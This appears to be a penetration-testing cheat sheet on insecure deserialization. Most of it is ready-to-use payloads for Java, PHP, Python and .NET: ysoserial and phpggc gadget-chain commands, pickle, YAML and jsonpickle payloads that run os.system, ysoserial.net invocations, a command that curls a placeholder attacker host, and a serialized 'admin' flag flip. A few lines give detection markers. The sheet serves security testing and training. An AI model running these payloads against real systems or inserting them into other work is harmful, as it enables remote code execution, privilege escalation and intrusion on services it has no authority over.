---
title: "Insecure Deserialization Cheat Sheet: Java, PHP and .NET"
description: >-
  Insecure deserialization references for Java, PHP, Python and .NET, including format recognition, gadget tools and object execution behavior.
icon: box-archive
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Deserialization

## Deserialization — Cheat Sheet

{% hint style="info" %}
**What is Deserialization?**

Insecure deserialization occurs when untrusted serialized data is reconstructed with unsafe object types or behavior. Impact depends on available classes, loading rules, signatures, and object hooks; a recognizable format does not guarantee an exploitable gadget chain.
{% endhint %}

<details open>

<summary>Java (ysoserial)</summary>

{% code title="Java" overflow="wrap" %}
```bash
java -jar ysoserial.jar CommonsCollections1 "id"
```
{% endcode %}

{% code title="Java" overflow="wrap" %}
```bash
java -jar ysoserial.jar CommonsCollections6 "curl http://ATTACKER"
```
{% endcode %}

{% code title="Java" overflow="wrap" %}
```bash
java -jar ysoserial.jar URLDNS "http://ATTACKER/canary"
```
{% endcode %}

{% code title="Java" overflow="wrap" %}
```bash
java -jar ysoserial.jar Spring1 "id"
```
{% endcode %}

{% code title="Java" overflow="wrap" %}
```bash
java -jar ysoserial.jar Jdk7u21 "id"
```
{% endcode %}

{% code title="Detection: Java serialization markers" overflow="wrap" %}
```text
Look for: rO0AB (base64) or aced0005 (hex) — Java serialized markers
```
{% endcode %}

</details>

<details open>

<summary>PHP (phpggc)</summary>

{% code title="PHP" overflow="wrap" %}
```text
phpggc Monolog/RCE1 system id
```
{% endcode %}

{% code title="PHP" overflow="wrap" %}
```text
phpggc Laravel/RCE1 system id
```
{% endcode %}

{% code title="PHP" overflow="wrap" %}
```text
phpggc Symfony/RCE1 system id
```
{% endcode %}

{% code title="PHP" overflow="wrap" %}
```text
phpggc Guzzle/RCE1 system id
```
{% endcode %}

{% code title="Detection: PHP serialization format" overflow="wrap" %}
```text
Look for: O:4:"User" — PHP serialized object format
```
{% endcode %}

{% code title="Manual boolean flip in serialized data" overflow="wrap" %}
```text
Modify s:5:"admin";b:0; → s:5:"admin";b:1;
```
{% endcode %}

</details>

<details open>

<summary>Python (pickle)</summary>

{% code title="Python" overflow="wrap" %}
```python
import pickle,os;class E:__reduce__=lambda s:(os.system,('id',));pickle.dumps(E())
```
{% endcode %}

{% code title="Python" overflow="wrap" %}
```text
!!python/object/apply:os.system ["id"]
```
{% endcode %}

{% code title="Python" overflow="wrap" %}
```json
{"py/reduce":[{"py/function":"os.system"},{"py/tuple":["id"]}]}
```
{% endcode %}

{% code title="Detection: pickle protocol markers" overflow="wrap" %}
```text
Look for: \x80\x04\x95 — Python pickle markers
```
{% endcode %}

</details>

<details open>

<summary>.NET (ysoserial.net)</summary>

{% code title=".NET" overflow="wrap" %}
```text
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o raw -c "id"
```
{% endcode %}

{% code title=".NET" overflow="wrap" %}
```text
ysoserial.exe -g ObjectDataProvider -f Json.Net -o raw -c "id"
```
{% endcode %}

{% code title=".NET" overflow="wrap" %}
```text
ysoserial.exe -g WindowsIdentity -f BinaryFormatter -o base64 -c "id"
```
{% endcode %}

{% code title="Detection: .NET serialization markers" overflow="wrap" %}
```text
Look for: AAEAAAD// (base64) — .NET BinaryFormatter marker
```
{% endcode %}

</details>
